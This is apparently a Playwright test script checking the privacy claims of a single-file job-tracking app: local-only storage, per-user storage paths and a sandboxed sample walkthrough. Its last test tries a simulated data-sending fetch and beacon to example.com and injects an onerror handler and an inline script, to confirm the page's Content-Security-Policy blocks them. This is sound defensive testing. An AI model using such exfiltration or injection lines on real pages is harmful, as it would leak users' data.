#!/usr/bin/env node
// Next Gig AI — privacy tests for the single-file app.
// Checks, in headless Chromium with synthetic data only, the promises in PRIVACY.md:
//  1. Signed out, data is kept only in this browser, and using the app sends none of it anywhere.
//  2. Signed in (a stand-in for claude.ai's storage), every read and write stays under the member's
//     own data/users/<their id>/ path. Nothing is read from or written to another person's path.
//  3. Two people signed in on one browser never see each other's buddy lists.
//  4. The sample walkthrough is a sandbox: it never writes to the member's browser storage or
//     account, blocks delete, restore and sharing, and exiting brings back the member's own data.
// Run: cd tests && npm ci && npx playwright install chromium && node privacy.mjs
// Set CHROME_PATH to use an installed Chrome instead of Playwright's download.
import { chromium } from 'playwright';
import { createServer } from 'node:http';
import { readFileSync, existsSync, statSync, writeFileSync, mkdtempSync } from 'node:fs';
import { join, dirname, extname, normalize } from 'node:path';
import { tmpdir } from 'node:os';
import { fileURLToPath } from 'node:url';

const HERE = dirname(fileURLToPath(import.meta.url));
const ROOT = join(HERE, '..');
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.mjs': 'text/javascript', '.json': 'application/json', '.webmanifest': 'application/manifest+json', '.png': 'image/png' };
const server = createServer((req, res) => {
  let p = normalize(decodeURIComponent(new URL(req.url, 'http://x').pathname)).replace(/^([/\\])+/, '');
  if (p === '' || p.endsWith('/')) p += 'index.html';
  const f = join(ROOT, p);
  if (!f.startsWith(ROOT) || !existsSync(f) || statSync(f).isDirectory()) { res.statusCode = 404; return res.end(); }
  res.setHeader('content-type', TYPES[extname(f)] || 'application/octet-stream');
  res.end(readFileSync(f));
}).listen(0, '127.0.0.1');
await new Promise((r) => server.once('listening', r));
const BASE = `http://127.0.0.1:${server.address().port}/`;

const browser = await chromium.launch(process.env.CHROME_PATH ? { executablePath: process.env.CHROME_PATH } : {});
let fail = 0;
const ok = (m) => console.log('  ✓ ' + m);
const bad = (m) => { console.log('  ✗ ' + m); fail++; };
const check = (cond, yes, no) => (cond ? ok(yes) : bad(no));

// A unique string planted in the member's data. If it ever shows up in a request, data left the page.
const MARK = 'Zq7Private' + Date.now().toString(36);
// Names that exist only in the made-up sample person's data.
const SAMPLE = /Northwind AI|Priya Shah|Grace Kim|Jordan resume \(sample\)/;

// Stand-in for the claude.ai runtime: window.claude.use('user'|'db') for one signed-in person.
// Every db path the page touches is recorded in window.__dbLog; documents live in window.__dbStore.
function fakeClaude(uid) {
  return `(() => {
    const store = {}; const log = window.__dbLog = []; window.__dbStore = store;
    const snap = (id, v) => ({ id, exists: v !== undefined, metadata: { fromCache: false }, data: () => v });
    const doc = (path) => ({
      async get() { log.push(['get', path]); return snap(path.split('/').pop(), store[path]); },
      async set(v) { log.push(['set', path, JSON.stringify(v)]); if (window.__hold) await window.__hold; store[path] = v; },
      async delete() { log.push(['delete', path]); delete store[path]; },
    });
    const collection = (path) => ({
      doc: (k) => doc(path + '/' + k),
      async get() { log.push(['list', path]); return { docs: Object.keys(store).filter((k) => k.startsWith(path + '/')).map((k) => snap(k.slice(path.length + 1), store[k])) }; },
    });
    const user = { async id() { return ${JSON.stringify(uid)}; }, async me() { return { name: ${JSON.stringify(uid)} + ' Tester', email: ${JSON.stringify(uid)} + '@example.com' }; } };
    window.claude = { use: async (n) => (n === 'user' ? user : n === 'db' ? { collection, doc } : null) };
  })();`;
}

async function fresh(ctx) {
  const page = await (ctx || (await browser.newContext({ viewport: { width: 390, height: 844 } }))).newPage();
  page.errors = []; page.outbound = [];
  page.on('pageerror', (e) => page.errors.push(e.message));
  page.on('request', (r) => {
    const u = r.url();
    if (!u.startsWith(BASE) && !/^(data|blob):/.test(u)) page.outbound.push({ url: u, method: r.method(), body: r.postData() || '' });
  });
  return page;
}
async function test(name, fn, ctx) {
  const page = await fresh(ctx);
  try { await fn(page); if (page.errors.length) bad(`${name}: page errors: ${page.errors.join(' | ')}`); }
  catch (e) { bad(`${name}: ${e.message.split('\n')[0]}`); }
  finally { if (!ctx) await page.context().close(); }
}
const mainText = (page) => page.evaluate(() => document.querySelector('main').innerText);
const stored = (page) => page.evaluate(() => Object.fromEntries(Object.keys(localStorage).filter((k) => k.startsWith('aigovops-nextgig')).map((k) => [k, localStorage.getItem(k)])));
async function addJob(page, company) {
  await page.evaluate(() => { location.hash = 'pipeline'; });
  await page.click('[data-a="addjob"]');
  await page.fill('#f-company', company);
  await page.fill('#f-role', 'AI Governance Lead');
  await page.click('#frm button[type="submit"]');
}
const go = (page, h) => page.evaluate((x) => { location.hash = x; }, h).then(() => page.waitForTimeout(150)).then(() => h === 'start' && page.evaluate(() => { const d = document.getElementById('frmore'); if (d) d.open = true; }));

console.log('\n  [signed out: kept in this browser, sent nowhere]');
await test('signed out', async (page) => {
  await page.goto(BASE);
  await addJob(page, MARK + ' Health');
  await page.evaluate(() => { location.hash = 'profile'; });
  await page.waitForTimeout(150);
  await page.locator('[data-pf="name"]').first().fill(MARK).catch(() => {});
  for (const v of ['today', 'pipeline', 'network', 'coffee', 'pod', 'interview', 'data', 'reflect', 'start']) await go(page, v);
  const s = await stored(page);
  check(JSON.stringify(s).includes(MARK), 'entries saved in this browser', 'entries not found in this browser');
  const leak = page.outbound.filter((r) => (r.url + r.body).includes(MARK));
  check(!leak.length, 'no request carries the member’s data', `member data sent to ${leak.map((r) => r.url).join(', ')}`);
  const posts = page.outbound.filter((r) => r.method !== 'GET');
  check(!posts.length, 'no request sends anything off the page (no POST, PUT or beacon)', `sent ${posts.map((r) => r.method + ' ' + r.url).join(', ')}`);
  const hosts = [...new Set(page.outbound.map((r) => new URL(r.url).host))];
  check(!hosts.length, 'no third-party hosts contacted', `contacted ${hosts.join(', ')}`);
});

console.log('\n  [signed in: only your own private path]');
{
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 } });
  await ctx.addInitScript(fakeClaude('alice'));
  await test('signed in as alice', async (page) => {
    await page.goto(BASE);
    await page.waitForFunction(() => /Signed in/.test(document.getElementById('acct').textContent), null, { timeout: 15000 });
    await addJob(page, MARK + ' Labs');
    await page.waitForTimeout(900);
    const log = await page.evaluate(() => window.__dbLog);
    const foreign = log.filter(([, p]) => !p.startsWith('data/users/alice/') && p !== 'data/users/alice');
    check(log.length > 0, `reads and writes go to the account (${log.length} calls)`, 'no account calls');
    check(!foreign.length, 'every read and write is under data/users/alice/', `touched ${foreign.map((x) => x[1]).join(', ')}`);
    check(log.some(([k, p, v]) => k === 'set' && p === 'data/users/alice/state' && v.includes(MARK)), 'the job was saved to alice’s own state', 'job not saved to alice’s state');
    const s = await stored(page);
    check(!JSON.stringify(s).includes(MARK), 'signed-in entries are not copied into browser storage', 'signed-in entries were written to browser storage');
    await page.evaluate(() => { location.hash = 'interview'; });
    await page.waitForTimeout(150);
    check(!(await page.locator('.wbc').count()), 'no "Works best in Claude" labels inside Claude (#62)', 'Claude-only labels shown inside Claude');
    const leak = page.outbound.filter((r) => (r.url + r.body).includes(MARK));
    check(!leak.length, 'no request carries the member’s data', `member data sent to ${leak.map((r) => r.url).join(', ')}`);
  }, ctx);
  await test('signed in: a change is saved at once when the page is hidden (#50)', async (page) => {
    await page.goto(BASE);
    await page.waitForFunction(() => /Signed in/.test(document.getElementById('acct').textContent), null, { timeout: 15000 });
    await addJob(page, MARK + ' Hidden');
    await page.evaluate(() => { window.__dbLog.length = 0; Object.defineProperty(document, 'hidden', { configurable: true, get: () => true }); document.dispatchEvent(new Event('visibilitychange')); });
    const log = await page.evaluate(() => window.__dbLog);
    check(log.some(([k, p, v]) => k === 'set' && p === 'data/users/alice/state' && String(v).includes(MARK + ' Hidden')), 'hiding the page writes the pending change straight away', 'the pending change was not written when the page was hidden');
  }, ctx);
  await test('signed in: a newer change is sent on hide even while an older write is in flight (#50)', async (page) => {
    await page.goto(BASE);
    await page.waitForFunction(() => /Signed in/.test(document.getElementById('acct').textContent), null, { timeout: 15000 });
    await page.evaluate(() => { window.__hold = new Promise(() => {}); });
    await addJob(page, MARK + ' First');
    await page.waitForFunction(() => window.__dbLog.some(([k, , v]) => k === 'set' && String(v).includes('First')), null, { timeout: 5000 });
    await addJob(page, MARK + ' Second');
    await page.evaluate(() => { Object.defineProperty(document, 'hidden', { configurable: true, get: () => true }); document.dispatchEvent(new Event('visibilitychange')); });
    const log = await page.evaluate(() => window.__dbLog);
    check(log.some(([k, p, v]) => k === 'set' && p === 'data/users/alice/state' && String(v).includes(MARK + ' Second')), 'the newest change is sent at once even with an earlier write still pending', 'the newest change waited behind a pending write');
  }, ctx);
  await ctx.close();
}

console.log('\n  [two people, one browser]');
{
  const vcf = join(mkdtempSync(join(tmpdir(), 'ng-')), 'contacts.vcf');
  writeFileSync(vcf, `BEGIN:VCARD\nVERSION:3.0\nFN:${MARK} Buddy\nORG:Example Co\nTITLE:Director\nEMAIL:buddy@example.com\nEND:VCARD\n`);
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 } });
  let who = 'alice';
  await ctx.exposeFunction('__who', () => who);
  await ctx.addInitScript(fakeClaude('alice'));
  const page = await fresh(ctx);
  await page.goto(BASE + '#buddies');
  await page.waitForFunction(() => /Signed in/.test(document.getElementById('acct').textContent), null, { timeout: 15000 });
  await page.setInputFiles('#ph-file', vcf);
  await page.waitForTimeout(300);
  check((await mainText(page)).includes(MARK), 'alice loads her contacts into Buddy search', 'contacts did not load');
  await page.close();
  // Same browser profile, now bob signs in.
  const ctx2page = await ctx.newPage();
  await ctx2page.addInitScript(fakeClaude('bob'));
  ctx2page.errors = []; ctx2page.on('pageerror', (e) => ctx2page.errors.push(e.message));
  await ctx2page.goto(BASE + '#buddies');
  await ctx2page.waitForFunction(() => /Signed in as bob/.test(document.getElementById('acct').textContent), null, { timeout: 15000 });
  await ctx2page.waitForTimeout(200);
  check(!(await mainText(ctx2page)).includes(MARK), 'bob, signed in on the same browser, does not see alice’s contacts', 'bob can see alice’s contacts');
  const log = await ctx2page.evaluate(() => window.__dbLog);
  check(log.every(([, p]) => p.startsWith('data/users/bob')), 'bob’s session only touches data/users/bob/', 'bob’s session touched another path');
  const aliceKey = (keys) => keys.filter((k) => /^aigovops-nextgig-buddies-v1-u/.test(k)).length;
  const before = aliceKey(await ctx2page.evaluate(() => Object.keys(localStorage)));
  await ctx2page.evaluate(() => { location.hash = 'data'; });
  await ctx2page.waitForTimeout(150);
  await ctx2page.click('[data-a="clear"]'); await ctx2page.click('[data-a="clear"]');
  await ctx2page.waitForTimeout(400);
  check(before === 1 && aliceKey(await ctx2page.evaluate(() => Object.keys(localStorage))) === 1, 'bob’s Delete all my data leaves alice’s buddy list alone', 'bob’s delete removed alice’s buddy list');
  if (ctx2page.errors.length) bad('page errors: ' + ctx2page.errors.join(' | '));
  await ctx.close();
}

console.log('\n  [sample walkthrough is a sandbox]');
await test('walkthrough signed out', async (page) => {
  await page.goto(BASE);
  await addJob(page, MARK + ' Bank');
  const before = await stored(page);
  await page.goto(BASE + '#demo');
  await page.waitForTimeout(300);
  check(/Sample walkthrough/.test(await mainText(page)) && /Step 1 of/.test(await mainText(page)), '#demo opens the walkthrough at step 1', 'walkthrough did not open');
  // Walk every step, and change things on the way.
  for (let i = 0; i < 7; i++) {
    const t = await mainText(page);
    if (/Pipeline/.test(t) && (await page.$('[data-a="addjob"]'))) {
      await page.click('[data-a="addjob"]'); await page.fill('#f-company', 'Walkthrough Edit Co'); await page.fill('#f-role', 'Tester');
      await page.click('#frm button[type="submit"]');
    }
    await page.click('[data-a="tournext"]');
    await page.waitForTimeout(200);
  }
  await go(page, 'today');
  await page.click('[data-a="auto"]').catch(() => {});
  await page.waitForTimeout(150);
  check(/off in the sample walkthrough/.test(await page.textContent('#toast')), 'Claude features (Autopilot) are off in the walkthrough', 'Autopilot ran in the walkthrough');
  await go(page, 'pod');
  check(/Hired|hired/.test(await mainText(page)) && /Step 8 of 8/.test(await mainText(page)), 'walkthrough reaches the hired step', 'walkthrough did not reach the hired step');
  check(JSON.stringify(await stored(page)) === JSON.stringify(before), 'walkthrough wrote nothing to browser storage', 'walkthrough changed browser storage');
  // Blocked: delete, restore, backup, sharing.
  await go(page, 'data');
  await page.click('[data-a="clear"]'); await page.click('[data-a="clear"]').catch(() => {});
  await page.waitForTimeout(200);
  check(JSON.stringify(await stored(page)).includes(MARK), 'Delete all my data is blocked during the walkthrough', 'Delete during the walkthrough removed the member’s data');
  await page.click('[data-a="tournext"]').catch(() => {});
  await go(page, 'pod');
  await page.click('[data-a="tournext"]');
  await page.waitForTimeout(300);
  const after = await mainText(page);
  check(!/Sample walkthrough/.test(after), 'Finish removes the sample', 'walkthrough still showing after Finish');
  await go(page, 'pipeline');
  const pipe = await mainText(page);
  check(pipe.includes(MARK) && !SAMPLE.test(pipe) && !/Walkthrough Edit Co/.test(pipe), 'the member’s own pipeline is back, with no sample entries', 'own data not restored cleanly');
  check(!SAMPLE.test(JSON.stringify(await stored(page))), 'no sample entries in browser storage', 'sample entries leaked into browser storage');
  const leak = page.outbound.filter((r) => SAMPLE.test(decodeURIComponent(r.url) + r.body) || (r.url + r.body).includes(MARK));
  check(!leak.length, 'the walkthrough sent nothing anywhere', `sent ${leak.map((r) => r.url).join(', ')}`);
});

{
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 } });
  await ctx.addInitScript(fakeClaude('carol'));
  await test('walkthrough signed in', async (page) => {
    await page.goto(BASE);
    await page.waitForFunction(() => /Signed in/.test(document.getElementById('acct').textContent), null, { timeout: 15000 });
    await addJob(page, MARK + ' Robotics');
    await page.waitForTimeout(100); // a save is still pending when the walkthrough starts
    await go(page, 'start');
    await page.click('[data-a="demostart"]');
    await page.waitForTimeout(200);
    await page.click('[data-a="tournext"]'); await page.click('[data-a="tournext"]');
    await page.click('[data-a="log"]').catch(() => {});
    await page.waitForTimeout(1200);
    const log = await page.evaluate(() => window.__dbLog);
    const sets = log.filter(([k]) => k === 'set');
    check(!sets.some(([, , v]) => SAMPLE.test(v)), 'no sample entry was written to the account', 'sample entries written to the account');
    check(sets.some(([, , v]) => v.includes(MARK)), 'the save pending before the walkthrough still reached the account', 'the pending save was lost');
    // A save that already finished must not be written again when the walkthrough starts:
    // that would overwrite newer data from another device.
    await page.click('[data-a="demoexit"]');
    await addJob(page, MARK + ' Second');
    await page.waitForTimeout(1200);
    const n = await page.evaluate(() => window.__dbLog.filter(([k]) => k === 'set').length);
    await go(page, 'start');
    await page.click('[data-a="demostart"]');
    await page.waitForTimeout(800);
    check(await page.evaluate((m) => window.__dbLog.filter(([k]) => k === 'set').length === m, n), 'starting the walkthrough re-writes nothing already saved', 'starting the walkthrough re-wrote the account');
    await page.click('[data-a="demoexit"]');
    await page.waitForTimeout(200);
    await go(page, 'pipeline');
    check((await mainText(page)).includes(MARK) && !SAMPLE.test(await mainText(page)), 'exit brings back the member’s own data', 'own data missing after exit');
  }, ctx);
  await ctx.close();
}

console.log('\n  [the browser itself blocks sending (#65)]');
await test('content security policy', async (page) => {
  await page.goto(BASE);
  await page.waitForSelector('main > *');
  const r = await page.evaluate(async (mark) => {
    const out = {};
    try { await fetch('https://example.com/x?d=' + mark, { method: 'POST', body: mark }); out.fetch = 'sent'; } catch (e) { out.fetch = 'blocked'; }
    try { await fetch('/index.html'); out.self = 'sent'; } catch (e) { out.self = 'blocked'; }
    out.beacon = navigator.sendBeacon('https://example.com/b', mark) ? 'queued' : 'blocked';
    const d = document.createElement('div');
    d.innerHTML = '<img src="x" onerror="window.__inj=1">';
    document.body.append(d);
    const s = document.createElement('script'); s.textContent = 'window.__inj2=1'; document.body.append(s);
    await new Promise((res) => setTimeout(res, 300));
    out.handler = window.__inj ? 'ran' : 'blocked';
    out.script = window.__inj2 ? 'ran' : 'blocked';
    out.meta = !!document.querySelector('meta[http-equiv="Content-Security-Policy"][content*="connect-src \'none\'"]');
    return out;
  }, MARK);
  check(r.meta, 'the page carries a Content-Security-Policy with connect-src none', 'no CSP meta tag with connect-src none');
  check(r.fetch === 'blocked' && r.self === 'blocked', 'fetch is refused by the browser, even to the page\'s own site', 'a request was allowed: ' + JSON.stringify(r));
  check(r.handler === 'blocked' && r.script === 'blocked', 'an injected inline handler or script does not run', 'injected code ran: ' + JSON.stringify(r));
  await page.waitForTimeout(500);
  check(!page.outbound.length, 'nothing left the page, not even a beacon', 'requests left the page: ' + page.outbound.map((x) => x.url).join(', '));
  page.errors = page.errors.filter((e) => !/Content Security Policy|Failed to fetch/i.test(e));
});

await browser.close();
server.close();
console.log(fail ? `\n  ${fail} privacy test(s) failed\n` : '\n  all privacy tests passed\n');
process.exit(fail ? 1 : 0);
